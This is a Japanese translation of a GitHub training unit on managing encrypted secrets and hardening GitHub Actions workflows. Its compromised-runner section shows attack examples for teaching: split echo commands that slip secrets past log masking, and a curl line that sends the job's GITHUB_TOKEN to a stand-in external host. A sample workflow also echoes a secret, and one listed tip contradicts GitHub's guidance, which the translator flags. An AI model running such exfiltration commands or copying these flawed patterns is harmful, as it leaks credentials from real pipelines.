---
title: 暗号化されたシークレットを管理する
description: 暗号化されたシークレットの管理と使い方、GitHub Actionsのセキュリティ強化、アーティファクトのアテステーション、外部のシークレット管理ツールとの連携を学びます。
original:
  title: Manage encrypted secrets
  updated: 2024-11-21
  license: CC-BY-4.0
translated: 2026-12-24
---

シークレットは、トークンや認証情報など、人に見られてはいけない情報を保存する、暗号化された環境変数です。ワークフローやアクションの中で、必要なときに使えます。シークレットを作ると、それが定義されたOrganization、リポジトリ、環境にアクセスする権限のあるワークフローとアクションから使えるようになります。

このユニットでは、GitHub Enterprise CloudとGitHub Enterprise Serverのツールや進め方を使って、暗号化されたシークレットを管理する方法を学びます。ワークフローやアクションの中での使い方も見ていきます。

## Enterpriseでシークレットを管理する {#manage-encrypted-secrets-in-the-enterprise}

GitHub Actionsでは、APIキー、認証トークン、パスワード、証明書などの機密情報を、暗号化されたシークレットとして安全に保存して使えます。シークレットは安全に保管され、ワークフローに渡されます。ログやソースコードには出ないように作られています。

Enterpriseでは、シークレットをきちんと管理することが、セキュリティを保ち、コンプライアンスの要件を満たし、効率よく運用するための鍵になります。シークレットは、**Enterprise**、**Organization**、**リポジトリ**、**環境**の4つのレベルで管理できます。

### シークレットの使える範囲 {#scope-of-encrypted-secrets}

安全に管理するには、シークレットがどこから使えるのかを知っておくことが欠かせません。

| **レベル** | **使える範囲** | **アクセスできる人** | **よくある使い方** |
| --- | --- | --- | --- |
| **Enterpriseのシークレット** | GitHub Enterprise CloudのOrganizationの、すべてのリポジトリ | Enterpriseのオーナー、セキュリティ管理者 | いくつものリポジトリで認証情報を共有する |
| **Organizationのシークレット** | Organizationのすべてのリポジトリ。選んだリポジトリだけに絞ることもできる | Organizationのオーナー、セキュリティ管理者 | クラウドサービスや共有のデータベースにアクセスする |
| **リポジトリのシークレット** | 1つのリポジトリだけ | リポジトリの管理者、ワークフローを動かす人 | 1つのリポジトリの、デプロイの認証情報を守る |
| **環境のシークレット** | リポジトリの中の、ステージングや本番などのデプロイ先の環境 | その環境でワークフローを動かす人 | デプロイ先の環境ごとに認証情報を分ける |

**押さえておきたいこと**

* **Enterpriseのシークレット**は、GitHub Enterprise Cloudだけの機能で、組織全体の集中管理に使う。
* **Organizationのシークレット**は、アクセスを細かく制御でき、特定のリポジトリだけに絞れる。
* **環境のシークレット**は、使えるワークフローの環境を絞り、うっかり漏れるのを防ぐ。

> [!TRANSLATOR]
> 今の[GitHub Docs](https://docs.github.com/en/actions/concepts/security/secrets)で、GitHub Actionsのシークレットを置ける場所として書かれているのは、Organization、リポジトリ、環境の3つです。Enterpriseのレベルは出てきません（2026年12月24日に確認）。このモジュールの確認問題も、3つを正解にしています。

## Organizationのシークレットを管理する {#manage-encrypted-secrets-at-organization-level}

Organizationのレベルで暗号化されたシークレットを作ると、大事な情報を守りながら、いくつものリポジトリのシークレットを管理する手間を減らせます。

たとえば、Organizationでワークフローを書いている開発者の何人かが、本番にデプロイするための認証情報を必要としているとします。認証情報を直接教えて回る代わりに、Organizationのレベルでシークレットを作っておけば、中身を見せずにワークフローで使えます。

作るには、Organizationの**Settings**を開き、サイドバーで**Secrets and variables > Actions > New organization secret**を選びます。表示された画面で、名前と値を入力し、使えるリポジトリのポリシーを選びます。

:::image type="content" source="media/add-org-secret.png" alt-text="Organizationの新しいシークレットを作る画面。":::

保存すると、一覧のシークレットの下に、アクセスのポリシーが表示されます。

:::image type="content" source="media/secret-access-policy.png" alt-text="シークレットの一覧。アクセスのポリシーが表示されている。":::

**Update**を選ぶと、シークレットに設定した権限を詳しく見られます。

### GitHub CLIでOrganizationのシークレットを管理する {#manage-organization-level-encrypted-secrets-via-github-cli}

- **Organizationのシークレットを作る**

  ```sh
  gh secret set SECRET_NAME --org my-org --body "super-secret-value"
  ```

- **Organizationのシークレットを一覧にする**

  ```sh
  gh secret list --org my-org
  ```

- **今あるシークレットを更新する**

  ```sh
  gh secret set SECRET_NAME --org my-org --body "new-secret-value"
  ```

- **シークレットを削除する**

  ```sh
  gh secret delete SECRET_NAME --org my-org
  ```

#### セキュリティで気を付けること {#security-considerations-for-organization-secrets}

- 最初からすべてのリポジトリに許可せず、**特定のリポジトリだけに絞る**。
- **ロールベースのアクセス制御（RBAC）**を使い、許可した人だけがシークレットを作成、更新、削除できるようにする。
- **アクセスの記録を定期的に確かめ**、不正な使い方や怪しい動きを見つけて対応する。

## リポジトリのシークレットを管理する {#manage-encrypted-secrets-at-the-repository-level}

シークレットを1つのリポジトリだけで使うようにする方法です。GitHub Enterprise CloudでもGitHub Enterprise Serverでも使えます。

### リポジトリのシークレットを作る {#create-a-repository-level-secret}

1. リポジトリの**Settings**を開きます。
2. **Secrets and variables > Actions**を選び、**New repository secret**を選びます。
3. シークレットの名前と値を入力します。

:::image type="content" source="media/secret-repo.png" alt-text="リポジトリの新しいシークレットを作る画面。":::

### CLIでリポジトリのシークレットを管理する {#manage-repository-level-encrypted-secrets-via-cli}

* **リポジトリのシークレットを一覧にする**

  ```sh
  gh secret list --repo my-repo
  ```

* **リポジトリのシークレットを更新する**

  ```sh
  gh secret set SECRET_NAME --repo my-repo --body "new-secret-value"
  ```

* **リポジトリのシークレットを削除する**

  ```sh
  gh secret delete SECRET_NAME --repo my-repo
  ```

## アクションとワークフローでシークレットを使う {#access-encrypted-secrets-within-actions-and-workflows}

### ワークフローの中で使う {#in-workflows}

シークレットは、`secrets`コンテキストで読みます。`with`で入力として渡すか、`env`で環境変数に設定します。

```yml
steps:
  - name: Hello world action
    uses: actions/hello-world@v1
    with:
      # シークレットを、アクションの入力として渡す
      super_secret: ${{ secrets.SuperSecret }}
    env:
      # シークレットを、環境変数に設定する
      super_secret: ${{ secrets.SuperSecret }}
```

- **`with`を使う**: シークレットを、入力パラメーターとしてアクションに渡します。アクションの`action.yml`に入力が定義されているときに、よく使います。

- **`env`を使う**: シークレットを、環境変数としてステップに渡します。ステップのコマンドや、アクションの中のスクリプトが、環境変数を読むときに便利です。

### アクションの中で使う {#in-actions}

カスタムアクションの中でシークレットを使うには、メタデータファイル`action.yml`に入力として定義し、アクションのコードから環境変数として読みます。

```yml
inputs:
  super_secret:
    description: 'My secret token'
    required: true
```

```js
// Actions Toolkitを使って入力を読む
const core = require('@actions/core');
const token = core.getInput('super_secret');
```

- **`action.yml`で定義する**: シークレットを、必須か、省略できる入力として書きます。

- **コードの中で読む**: [Actions Toolkit](https://github.com/actions/toolkit)で読むのがおすすめです。環境変数に設定されていれば、環境変数からも読めます。

> [!WARNING]
> アクションのソースコードに、シークレットを直接書いてはいけません。入力とシークレットを安全に扱うために、コードの中では**Actions Toolkitを使ってください**。

## GitHub Actionsのセキュリティを強化する {#configure-security-hardening-for-github-actions}

GitHub Actionsのセキュリティ強化は、ソフトウェアのサプライチェーンを守ることにつながります。ここからは、ワークフローで使うアクションの安全を高める、おすすめの方法を見ていきます。

### スクリプトインジェクション攻撃を防ぐ {#identify-best-practices-for-mitigating-script-injection-attacks}

スクリプトインジェクション攻撃を防ぐベストプラクティスには、次のものがあります。

1. *インラインスクリプトの代わりに、JavaScriptアクションを使う*: コンテキストの値をインラインスクリプトに埋め込まず、引数として受け取るJavaScriptアクションに渡します。シェルのコマンドを組み立てるのにコンテキストの値を直接使わなくなるので、スクリプトインジェクションのリスクが減ります。

   JavaScriptアクションに変数を入力として渡すと、スクリプトインジェクション攻撃に使われるのを防ぎやすくなります。

   ```yml
    uses: fakeaction/checktitle@v3
    with:
      title: ${{ github.event.pull_request.title }}
   ```

2. *インラインスクリプトでは、いったん環境変数に入れる*: インラインスクリプトを使うときは、コマンドで使う前に、値を環境変数に入れます。スクリプトが動く前に値が決まるので、スクリプトインジェクションのリスクが減ります。たとえば`github.event.pull_request.title`を環境変数に入れておくと、インジェクションの脆弱性を防ぎやすくなります。

   ```yml
   - name: Check PR title
       env:
         TITLE: ${{ github.event.pull_request.title }}
       run: |
         if [[ "$TITLE" =~ ^octocat ]]; then
         echo "PR title starts with 'octocat'"
         exit 0
         else
         echo "PR title did not start with 'octocat'"
         exit 1
         fi
   ```

   > [!TRANSLATOR]
   > 原文のコードは、`env`と`run`の字下げが深すぎます。実際に使うときは、`name`と同じ深さにそろえてください。

   :::image type="content" source="media/pull-request.png" alt-text="プルリクエストの画面。タイトルを調べるチェックが成功している。":::

   :::image type="content" source="media/workflow.png" alt-text="ワークフローの実行画面。Check PR titleのステップが成功している。":::

3. **ワークフローテンプレートで、コードスキャンを取り入れる**: リポジトリの**Actions**タブを開き、左側の**New Workflow**ボタンを選びます。**Choose a workflow**の画面で**Security**の欄を探すと、セキュリティ用のワークフローテンプレートがあります。

   CodeQLのスキャンを、特定のイベントで動くように設定します。ブランチのファイルを調べ、ワークフローで使っているアクションから、スクリプトインジェクションを含むCWE（Common Weakness Enumeration、共通脆弱性タイプ）を見つけて知らせてくれます。

   :::image type="content" source="media/new-workflow.png" alt-text="リポジトリのActionsタブの画面。New workflowボタンが強調されている。":::

   :::image type="content" source="media/codeql.png" alt-text="Choose a workflowの画面。Securityの欄にあるCodeQL Analysisが強調されている。":::

4. *トークンの権限を絞る*: トークンを作るときは、必ず最小権限の原則（`rule of least privilege`）に従います。目的の作業に必要な、いちばん小さい権限だけを付けるということです。

### サードパーティのアクションを安全に使う {#best-practices-for-securely-using-third-party-actions}

サードパーティのアクションをワークフローに入れるときは、次のベストプラクティスに従ってください。

1. **タグで固定するのは、作者を信頼できるときだけにする**

   `v1`や`v2`のようなバージョンのタグは、アクションの作者が確認済みで信頼できるときだけ使います。将来のリリースで思わぬ変更が入るリスクを減らせます。

   ```yml
   - name: Checkout
     uses: actions/checkout@v4  # バージョンのタグで固定
   ```

2. **できるだけ、完全なコミットSHAで固定する**

   完全なコミットSHAで固定すると、アクションの中身が変わることはありません。コミットSHAが、思っているリポジトリのものかどうかを必ず確かめてください。

   ```yml
   - name: Checkout
     uses: actions/checkout@1e31de5234b9f8995739874a8ce0492dc87873e2  # コミットSHAで固定
   ```

3. **アクションのソースコードを確かめる**

   データを安全に扱っているか、思わぬ動きや悪意のある動きがないかを、ソースコードで確かめます。

### 信頼できるアクションの見分け方 {#indicators-of-a-trustworthy-third-party-action}

信頼できるアクションを使えば、ワークフローのリスクが減ります。

- **確認済みのバッジを探す**: 信頼できるアクションは、GitHub Marketplaceで、名前の横に**Verified creator**のバッジが付いています。作者をGitHubが確認したという印です。

- **説明を確かめる**: `action.yml`がきちんと書かれていて、アクションの動きが分かりやすく説明されているかを見ます。

:::image type="content" source="media/marketplace.png" alt-text="GitHub Marketplaceの画面。確認済みの作者のアクションに、バッジが付いている。":::

### Dependabotでアクションを最新に保つ {#use-dependabot-version-updates-to-keep-actions-up-to-date}

Dependabotのバージョン更新を有効にすると、GitHub Actionsの依存関係が、自動で新しく安全な状態に保たれます。

### ランナーに侵入されると何が起きるか {#potential-impact-of-a-compromised-runner}

ランナーに侵入されたときに、悪用されるおそれのある攻撃の経路を説明します。

#### ランナーからデータを持ち出される {#exfiltration-of-data-from-a-runner}

GitHub Actionsは、ログに出たシークレットを自動で隠します。ただし、完全に守れるわけではありません。侵入した攻撃者は、わざとログに出力してシークレットを読み取れます。たとえば、次のように分割して出力します。

```sh
echo ${SOME_SECRET:0:4}
echo ${SOME_SECRET:4:200}
```

侵入したランナーから、スクリプトでHTTPリクエストを送り、シークレットやリポジトリの大事なデータを、外部のサーバーに転送することもできます。

#### シークレットを読まれる {#access-to-secrets}

フォークしたリポジトリから`pull_request`イベントで起動したワークフローは、読み取り権限しかなく、シークレットも読めません。ただし、権限はイベントの種類によって違います。`issue_comment`、`issues`、`push`や、同じリポジトリのブランチからの`pull_request`などです。ランナーに侵入されると、リポジトリのシークレットが漏れたり、書き込み権限のあるジョブの`GITHUB_TOKEN`が悪用されたりするおそれがあります。

* シークレットやトークンを環境変数に入れていると、`printenv`で直接読まれる。
* 式の中でシークレットを直接使っていると、値の入ったシェルスクリプトがディスクに保存され、読まれるおそれがある。
* カスタムアクションでは、シークレットをどう扱っているかによってリスクが変わる。たとえば、次のような場合です。

  ```yml
  uses: exampleaction/publish@v3
  with:
    key: ${{ secrets.PUBLISH_KEY }}
  ```

GitHub Actionsは、ワークフローや、使っているアクションの中で参照されていないシークレットを、メモリから消します。それでも、`GITHUB_TOKEN`と、実際に使っているシークレットは、ランナーに侵入されると盗まれるおそれが残ります。

#### ジョブの`GITHUB_TOKEN`を盗まれる {#stealing-a-jobs-github_token}

攻撃者に、ジョブの`GITHUB_TOKEN`を盗まれるおそれもあります。このトークンはGitHub Actionsが自動で用意するもので、権限は、ワークフローを動かしているリポジトリの中だけに限られます。ジョブが終わると期限が切れ、そのあとは使えません。

それでも、侵入されたランナーからは、ジョブが動いている間にすぐトークンを持ち出せます。攻撃者は、自分が管理するサーバーへのリクエストを自動化して、期限が切れる前にトークンを手に入れます。たとえば、次のようにします。

```sh
curl http://example.com?token=$GITHUB_TOKEN
```

#### リポジトリの中身を書き換えられる {#modification-of-repository-contents}

`GITHUB_TOKEN`が盗まれると、攻撃者のシステムからGitHubのAPIを呼び出して、リポジトリの中身を書き換えられるおそれがあります。

トークンの権限を最小にしておくと、このリスクを減らせます。ジョブに必要なものだけにアクセスできるようにしましょう。

### リポジトリをまたぐアクセスを管理する {#managing-cross-repository-access}

ワークフローからいくつものリポジトリにアクセスするときは、リスクがいちばん小さい認証情報を選ぶことが大切です。おすすめの順に並べると、次のようになります。

1. **`GITHUB_TOKEN`**

   GitHubが、ワークフローの実行のたびに自動で作るトークンです。使えるのはワークフローを起動した1つのリポジトリだけで、書き込み権限を持つユーザーと同じくらいの権限があります。ジョブが始まるときに作られ、ジョブが終わると期限が切れます。

   範囲が絞られていて安全なので、できるだけ`GITHUB_TOKEN`を使いましょう。詳しくは、[トークンの自動認証](https://docs.github.com/en/actions/security-for-github-actions/security-guides/automatic-token-authentication)を見てください。

2. **リポジトリのデプロイキー**

   ワークフローの中でGitを使ってクローンやプッシュをするなら、1つのリポジトリの読み取りか書き込みができるデプロイキーを使います。

   ただし、デプロイキーではGitHubのREST APIやGraphQL APIを使えません。APIが要らず、Gitのアクセスだけで足りるときに使ってください。

3. **GitHub Appのトークン**

   GitHub Appは、権限を細かく設定でき、選んだリポジトリだけにインストールできます。社内用のGitHub Appを作って必要なリポジトリにインストールし、ワークフローの中でそのAppとして認証すると、それらのリポジトリにアクセスできます。

   個人のトークンより、アクセスの管理も監査もしやすくなります。

4. **パーソナルアクセストークン（PAT）**

   ワークフローで、classicのパーソナルアクセストークンを使うのは避けましょう。そのユーザーに関係する、個人とOrganizationのすべてのリポジトリに広くアクセスできるので、大きなリスクになります。何人もが参加しているリポジトリで動かすと、書き込み権限のある人全員が、そのトークンの権限を持つのと同じことになります。

   どうしても個人のトークンを使うなら、Organization専用のアカウントで、**fine-grained PAT**を作ります。アクセスできるのは、ワークフローに必要なリポジトリだけに絞ってください。

   > [!NOTE]
   > この方法は規模を広げにくいので、できるだけ避けて、デプロイキーかGitHub Appを使いましょう。

   :::image type="content" source="media/personal-access-token.png" alt-text="新しいパーソナルアクセストークンを作るボタンの画面。":::

5. **個人アカウントのSSHキー**

   ワークフローで、個人アカウントのSSHキーを使ってはいけません。classicのPATと同じように、個人とOrganizationの、そのアカウントに関係するすべてのリポジトリにアクセスできてしまい、必要のないリスクを抱えることになります。

   Gitでクローンやプッシュをしたいだけなら、代わりにデプロイキーを使いましょう。範囲が絞られているので、関係のないリポジトリを危険にさらさず、個人の認証情報も要りません。

### GitHub Actionsのイベントを監査する {#audit-github-action-events}

どんな操作が、いつ、どの個人アカウントで行われたかは、「セキュリティログ（security log）」と「監査ログ（audit log）」に記録されます。セキュリティログには自分のユーザーアカウントのイベントが、監査ログにはOrganizationのイベントが残ります。両方を見ると、GitHub Actionsに関係するイベントを監査できます。

### GitHub ActionsでOIDCを使う {#using-oidc-with-github-actions}

OIDC（OpenID Connect）を使うと、ワークフローがクラウドの認証を直接受けられるように設定できます。認証情報をシークレットとして保存しておく必要がなくなります。

### アーティファクトのアテステーション {#artifact-attestations-for-github-actions}

アーティファクトのアテステーション（構成証明、attestation）は、ビルドのプロベナンス（provenance、どこでどう作られたかの記録）を示すものです。何が、どこで、どのように作られたのかを確かめられるので、ソフトウェアのサプライチェーンのセキュリティが高まります。

#### 何を証明できるか {#what-to-attest}

GitHub Actionsでは、バイナリとコンテナイメージについて、ビルドのプロベナンスとSBOM（Software Bill of Materials、ソフトウェア部品表）を証明できます。

#### ビルドのアテステーションを作る {#generating-artifact-attestations-for-builds}

ビルドのアテステーションを作るには、次の2つが要ります。

* ワークフローに、必要な権限が設定されている。
* ワークフローに、[attest-build-provenance](https://github.com/actions/attest-build-provenance)アクションを使うステップがある。

アテステーションは、ビルドのプロベナンスを証明します。リポジトリの**Actions**タブで見られます。

> [!TRANSLATOR]
> 今の[GitHub Docs](https://docs.github.com/en/actions/how-tos/secure-your-work/use-artifact-attestations/use-artifact-attestations)の例は、ビルドのプロベナンスにもSBOMにも、1つにまとまった`actions/attest@v4`を使っています。SBOMのときは、`sbom-path`を付けます（2026年12月24日に確認）。

:::image type="content" source="media/attestations.png" alt-text="リポジトリのActionsタブの画面。左側のAttestationsが強調されている。":::

##### バイナリのプロベナンスを証明する {#generating-an-attestation-for-build-provenance-of-binaries}

1. 証明したいバイナリをビルドするワークフローに、次の権限を必ず足します。

   ```yml
      permissions:
       id-token: write
       contents: read
       attestations: write
   ```

2. バイナリをビルドするステップのあとに、次のステップを必ず足します。

   ```yml
     - name: Generate artifact attestation
       uses: actions/attest-build-provenance@v2
       with:
        subject-path: 'PATH/TO/ARTIFACT'
    ```

> [!NOTE]
> `subject-path`には、証明するバイナリのパスを書きます。

##### コンテナイメージのプロベナンスを証明する {#generating-an-attestation-for-the-build-provenance-of-container-images}

1. コンテナイメージをビルドするワークフローに、次の権限を足します。

   ```yml
   permissions:
     id-token: write
     contents: read
     attestations: write
     packages: write
   ```

2. コンテナイメージをビルドしたあとに、次のステップを足します。

   ```yml
   - name: Generate artifact attestation
     uses: actions/attest-build-provenance@v2
     with:
       subject-name: ${{ env.REGISTRY }}/${{ env.IMAGE_NAME }}
       subject-digest: 'sha256:fedcba0...'
       push-to-registry: true
   ```

   > [!NOTE]
   > * `subject-name`には、`ghcr.io/user/app`や`acme.azurecr.io/user/app`のような、完全なイメージ名を書きます。タグは**入れないで**ください。
   > * `subject-digest`には、イメージのSHA256ダイジェストを、`sha256:HEX_DIGEST`の形で書きます。
   > * ワークフローで`docker/build-push-action`を使っているなら、その出力からダイジェストを取れます。詳しくは、[GitHub Actionsのワークフロー構文](https://docs.github.com/en/actions/writing-workflows/workflow-syntax-for-github-actions#jobsjob_idoutputs)を見てください。

#### SBOMのアテステーションを作る {#generating-attestations-for-sboms}

SBOMのアテステーションも作れます。手順は次のとおりです。

- 例のとおりに、ワークフローに必要な権限を設定する。
- ワークフローのステップで、アーティファクトのSBOMを作る。GitHub Marketplaceのanchore-sbom-actionが参考になります。
- attest-sbomアクションを使うステップを足す（例は下にあります）。

##### バイナリのSBOMを証明する {#generating-an-sbom-attestation-for-binaries}

1. SBOMのアテステーションを作るバイナリをビルドするワークフローに、次の権限を足します。

   ```yml
       permissions:
        id-token: write
        contents: read
        attestations: write
   ```

2. バイナリをビルドし、SBOMを作るステップのあとに、次のステップを足します。

   ```yml
       - name: Generate SBOM attestation
       uses: actions/attest-sbom@v1
       with:
         subject-path: 'PATH/TO/ARTIFACT'
         sbom-path: 'PATH/TO/SBOM'
   ```

`subject-path`には、SBOMが説明しているバイナリのパスを書きます。`sbom-path`には、作ったSBOMファイルのパスを書きます。

> [!TRANSLATOR]
> SBOMの2つの例は、原文のコードの字下げがずれています。実際に使うときは、`uses`と`with`を`name`と同じ深さにそろえてください。

##### コンテナイメージのSBOMを証明する {#generating-an-sbom-attestation-for-container-images}

1. SBOMのアテステーションを作るイメージをビルドするワークフローに、次の権限を必ず足します。

   ```yml
      permissions:
       id-token: write
       contents: read
       attestations: write
       packages: write
   ```

2. ビルドと、SBOMを作るステップのあとに、次のステップを必ず足します。

   ```yml
       - name: Generate SBOM attestation
       uses: actions/attest-sbom@v1
       with:
         subject-name: ${{ env.REGISTRY }}/PATH/TO/IMAGE
         subject-digest: 'sha256:fedcba0...'
         sbom-path: 'sbom.json'
         push-to-registry: true
   ```

`subject-name`には、完全なイメージ名を書きます。たとえば`ghcr.io/user/app`や`acme.azurecr.io/user/app`です。タグは入れないでください。

`subject-digest`には、証明する対象の`SHA256`ダイジェストを、`sha256:HEX_DIGEST`の形で書きます。ワークフローで`docker/build-push-action`を使っているなら、そのステップの出力のダイジェストを使えます（[build-push-action](https://github.com/docker/build-push-action?tab=readme-ov-file#outputs)）。出力の使い方について詳しくは、[GitHub Actionsのワークフロー構文](https://docs.github.com/en/actions/writing-workflows/workflow-syntax-for-github-actions#jobsjob_idoutputs)を見てください。

`sbom-path`には、証明したいSBOMファイル（JSON形式）のパスを書きます。

#### GitHub CLIでアテステーションを検証する {#verifying-artifact-attestations-with-the-github-cli}

ここまでに作ったアーティファクトのアテステーションは、GitHub CLIで検証できます。詳しくは、GitHub CLIのマニュアルの[attestationの項目](https://cli.github.com/manual/gh_attestation)を見てください。

> [!WARNING]
> アテステーションは、アーティファクトが安全だという保証ではありません。どのソースコードから、どんなビルドの手順で作られたのかをたどれるようにするものです。ソフトウェアを使うときは、自分でポリシーの基準を決め、中身を確かめ、リスクを理解したうえで判断してください。

### ワークフローでシークレットを使う例 {#access-encrypted-secrets-within-actions-and-workflows-1}

#### 例: ワークフローの中でシークレットを使う {#example-using-a-secret-in-a-workflow}

```yaml
name: Deploy Application

on:
  push:
    branches:
      - main

jobs:
  deploy:
    runs-on: ubuntu-latest
    steps:
      - name: Checkout repository
        uses: actions/checkout@v3

      - name: Use secret in a script
        run: echo "Deploying with API_KEY=${{ secrets.DEPLOYMENT_KEY }}"
```

#### ワークフローでシークレットを使うときのベストプラクティス {#best-practices-for-using-secrets-in-workflows}

- `echo ${{ secrets.SECRET_NAME }}`のように、**シークレットをログに出力しない**。
- 環境変数に入れるのではなく、**スクリプトのコマンドの中でシークレットを使う**。
- **できるだけ低いレベル**でシークレットを定義して、アクセスを絞る。
- **シークレットを定期的にローテーションし**、ワークフローも合わせて更新する。

> [!TRANSLATOR]
> 2つ目の項目は、[GitHub Docs](https://docs.github.com/en/actions/how-tos/write-workflows/choose-what-workflows-do/use-secrets)のおすすめとは逆です。GitHub Docsでは、コマンドラインでシークレットを渡すのをできるだけ避け、環境変数や標準入力などを使うようにすすめています（2026年12月24日に確認）。上のワークフローの例も、シークレットを`echo`で出力しているので、実際にはまねをしないでください。

## 外部のシークレット管理ツールを使う {#how-to-use-third-party-vaults}

HashiCorp Vault、AWS Secrets Manager、Azure Key Vaultなど、外部のシークレット管理ツールとGitHub Actionsを連携させている企業も多くあります。

### 1. HashiCorp Vault {#1-hashicorp-vault}

```yaml
- name: Fetch secret from Vault
  id: vault
  uses: hashicorp/vault-action@v2
  with:
    url: https://vault.example.com
    token: ${{ secrets.VAULT_TOKEN }}
    secret: secret/data/github/my-secret
```

### 2. AWS（Amazon Web Services）Secrets Manager {#2-aws-amazon-web-services-secrets-manager}

```yaml
- name: Retrieve AWS Secret
  run: |
    SECRET_VALUE=$(aws secretsmanager get-secret-value --secret-id my-secret | jq -r .SecretString)
    echo "SECRET_VALUE=${SECRET_VALUE}" >> $GITHUB_ENV
```

### 3. Azure Key Vault {#3-azure-key-vault}

```yaml
- name: Retrieve Azure Secret
  uses: Azure/get-keyvault-secrets@v1
  with:
    keyvault: "my-keyvault"
    secrets: "my-secret"
    azureCredentials: ${{ secrets.AZURE_CREDENTIALS }}
```

### 外部のツールを使うよさ {#benefits-of-using-third-party-vaults}

- **シークレットを1か所で管理**でき、セキュリティのリスクが減る。
- **シークレットを自動でローテーション**でき、セキュリティポリシーを守りやすい。
- **監査ログとアクセス制御**で、セキュリティを監視しやすくなる。
- **最小権限のアクセス**で、シークレットの不正な使用を防げる。
